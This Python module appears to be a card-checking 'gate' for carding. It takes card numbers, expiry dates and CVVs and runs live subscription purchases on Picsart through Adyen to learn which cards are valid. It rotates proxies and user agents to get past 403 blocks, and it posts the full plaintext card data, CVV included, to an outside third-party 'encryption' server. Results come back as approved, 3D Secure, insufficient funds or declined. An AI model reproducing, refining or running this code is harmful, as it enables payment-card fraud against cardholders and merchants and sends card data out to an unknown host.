import requests
import re
import uuid
import time
import json
import random
# Import proxy helpers from luma_gateway
from gates.luma import format_proxy_for_requests, create_session_with_proxy, get_available_proxy, release_proxy, user_agent_generator, get_proxy_display_name

def get_checkout_attempt_id(session):
    url = "https://checkoutanalytics-live.adyen.com/checkoutanalytics/v3/analytics"
    querystring = {"clientKey": "live_AWRY4KLIVNGCRDVAOUBDDX4OU4UE4VPH"}
    payload = {
        "version": "6.12.0",
        "channel": "Web",
        "platform": "Web",
        "buildType": "esm",
        "locale": "en-US",
        "referrer": "https://picsart.com/pricing/special-offer/gift",
        "screenWidth": 1920,
        "containerWidth": 0,
        "component": "scheme",
        "flavor": "components",
        "level": "all"
    }
    
    headers = {
        "Content-Type": "application/json",
        "Accept": "*/*",
        "Origin": "https://picsart.com",
        "Referer": "https://picsart.com/",
        "Accept-Language": "en-US,en;q=0.9",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-site"
    }
    
    try:
        response = session.post(url, json=payload, headers=headers, params=querystring, timeout=10)
        if response.status_code == 200:
            try:
                result = response.json()
                if isinstance(result, dict):
                    if 'checkoutAttemptId' in result:
                        return result['checkoutAttemptId']
                    elif 'id' in result:
                        return result['id']
            except:
                pass
    except Exception:
        pass
    return str(uuid.uuid4()) + str(int(time.time() * 1000)) + "C1DCEF21E46D212F48F5B8517E50932C590D7B5E0EF3A3977CB31686F71049F0"[:32]

def extract_access_token(html_content):
    pattern = r'"refreshTokenResJson":\s*{\s*"response":\s*{\s*"access_token":\s*"([^"]+)"'
    match = re.search(pattern, html_content)
    if match:
        return match.group(1)
    pattern2 = r'access_token":"([^"]+)"'
    match = re.search(pattern2, html_content)
    if match:
        return match.group(1)
    return None

def refresh_token(session):
    headers = {
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'Accept-Language': 'en-US,en;q=0.9',
        'Cache-Control': 'no-cache',
        'Pragma': 'no-cache',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Sec-Fetch-User': '?1'
    }
    try:
        response = session.get('https://picsart.com/pricing/special-offer/gift', headers=headers, timeout=15)
        if response.status_code == 200:
            access_token = extract_access_token(response.text)
            if access_token:
                return access_token
        elif response.status_code == 403:
            return "403_FORBIDDEN"
    except Exception:
        pass
    return None

def adyen_charge_30(ccx, proxy=None):
    parts = re.sub(r'[^0-9|]+', '', ccx).split('|')
    if len(parts) != 4:
        return {
            "status": "error", "message": "Invalid format", "result_type": "ERROR", "card_info": {},
        }

    cc, mm, yyyy, cvv = parts
    if len(yyyy) == 2: yyyy = '20' + yyyy
    brand = "visa" if cc[0] == "4" else "mc"

    current_proxy = proxy if proxy else get_available_proxy(ip_only=True)
    last_error = "Unknown Error"
    
    # زيادة عدد المحاولات إلى 10 لضمان تجاوز مشاكل البروكسي
    for attempt in range(10): 
        proxy_display = get_proxy_display_name(current_proxy) if current_proxy else "Direct"
        session = create_session_with_proxy(current_proxy)
        ua = user_agent_generator.get_random_user_agent()
        session.headers.update({
            'User-Agent': ua,
            'Accept-Language': 'en-US,en;q=0.9'
        })

        try:
            # Step 0: Get Token
            token_to_use = refresh_token(session)
            if token_to_use == "403_FORBIDDEN" or not token_to_use:
                last_error = "Token Blocked (403)" if token_to_use == "403_FORBIDDEN" else "Token Failed"
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                time.sleep(0.5)
                continue

            checkout_attempt_id = get_checkout_attempt_id(session)

            # Step 1: Encryption
            headers_enc = {
                'Accept': '*/*',
                'Content-Type': 'application/json',
                'Origin': 'https://picsart.com',
                'Referer': 'https://picsart.com/',
                'User-Agent': ua,
            }
            json_data = {
                'card': f'{cc}|{mm}|{yyyy}|{cvv}',
                'adyenKey': '10001|C6EF5A6E98A3FFE920C6347D16B8203F4A478CFA672D4CC76F3D0976AB81F51BFDCEB81155A05B677D7892F567BDBA9149009787838F9E7F619105717CB3A068FA636B9AF967876B978B0E55E53E86E58F4F62AA822FE79B0211B6A6007D461D7E13DFFD191EAD8AC6C1C877BB11A34544FE42B4FE021793C29620B896CBDC6C0680D0C6C9E59AC6239EDF5BE28DEB27DA9F535C3E6FFE1C2B4EFED06309F396AC3E532B3395A43B510293AEFF7D8EF9DEB36C98FF35C351DD5704BA14FE1BAC7A21FBB493F7CEA5CEBAB1BFE15CAF2BFBE9840353EE628B8915F8B3847AB8AE1761A15D506844E37C7104E466DE17D51625806692EC8C25072280D715319059',
                'version': '5.5.1',
                'origin': 'https://picsart.com',
                'originKey': 'live_AWRY4KLIVNGCRDVAOUBDDX4OU4UE4VPH',
            }
            
            # زيادة التايم أوت لخدمة التشفير
            response = session.post('https://asianprozyy.us/encrypt/adyenv2', headers=headers_enc, json=json_data, timeout=20)
            
            # التعامل مع أخطاء السيرفر (502, 500, etc.)
            if response.status_code in [500, 502, 503, 504]:
                last_error = f"Encryption Server Error ({response.status_code})"
                time.sleep(2) # انتظار بسيط قبل إعادة المحاولة
                continue

            if response.status_code == 403:
                last_error = "Encryption Blocked (403)"
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                continue
                
            response.raise_for_status()
            encrypt_data = response.json()

            if not encrypt_data.get('success'):
                last_error = "Encryption Service Error"
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                continue

            # Step 2: Final Purchase
            url_purchase = "https://api.picsart.com/shop/subscription/adyen/purchase"
            payload = {
                "items": [{"id": "gift_pro_monthly"}],
                "adyenData": {
                    "riskData": {"clientData": encrypt_data.get('riskData')},
                    "paymentMethod": {
                        "type": "scheme", "holderName": "John Doe",
                        "encryptedCardNumber": encrypt_data.get('encryptedCardNumber'),
                        "encryptedExpiryMonth": encrypt_data.get('encryptedExpiryMonth'),
                        "encryptedExpiryYear": encrypt_data.get('encryptedExpiryYear'),
                        "encryptedSecurityCode": "", "brand": brand,
                        "checkoutAttemptId": checkout_attempt_id
                    },
                    "browserInfo": {
                        "acceptHeader": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
                        "colorDepth": 24, "language": "en-US", "javaEnabled": False,
                        "screenHeight": 1080, "screenWidth": 1920, "userAgent": ua, "timeZoneOffset": -480
                    },
                    "origin": "https://picsart.com", "clientStateDataIndicator": True
                },
                "redirectUrl": "https%3A%2F%2Fpicsart.com%2Fpricing%2Fspecial-offer%2Fgift",
                "analyticsInfo": {"impact_click_id": ""}
            }
            
            headers_purchase = {
                "Authorization": f"Bearer {token_to_use}",
                "Content-Type": "application/json",
                "Origin": "https://picsart.com",
                "Referer": "https://picsart.com/",
                "X-App-Authorization": f"Bearer {token_to_use}",
                "User-Agent": ua,
                "Accept": "application/json, text/plain, */*",
                "Sec-Fetch-Dest": "empty",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Site": "same-site"
            }
            
            # زيادة التايم أوت لعملية الدفع
            response2 = session.post(url_purchase, json=payload, headers=headers_purchase, timeout=25)
            
            if response2.status_code == 403:
                last_error = "Purchase Blocked (403)"
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                continue

            if current_proxy: release_proxy(current_proxy)

            if response2.status_code in [200, 201]:
                result = response2.json()
                result_code = result.get('response', {}).get('resultCode', 'Unknown')
                if result_code == "Authorised":
                    return {"status": "approved", "message": "Authorised", "result_type": "CHARGE", "card_info": {}, "proxy_ip": proxy_display}
                elif result_code in ["RedirectShopper", "IdentifyShopper", "ChallengeShopper"]:
                    return {"status": "approved", "message": "3D Secure Required", "result_type": "OTP", "card_info": {}, "proxy_ip": proxy_display}
                else:
                    return {"status": "declined", "message": result_code, "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
            else:
                try:
                    err_json = response2.json()
                    err_msg = err_json.get('message', f"HTTP {response2.status_code}")
                    if "insufficient" in err_msg.lower() or "balance" in err_msg.lower():
                        return {"status": "approved", "message": "Insufficient Funds", "result_type": "INSUFFICIENT_FUNDS", "card_info": {}, "proxy_ip": proxy_display}
                except:
                    err_msg = f"HTTP {response2.status_code}"
                return {"status": "declined", "message": err_msg, "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}

        except Exception as e:
            last_error = str(e)
            if any(err in str(e).lower() for err in ['timeout', 'connection', 'proxy', '403']):
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                time.sleep(0.5)
                continue
            if current_proxy: release_proxy(current_proxy)
            return {"status": "error", "message": str(e), "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}
            
    return {"status": "declined", "message": f"Retry Limit Exceeded ({last_error})", "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
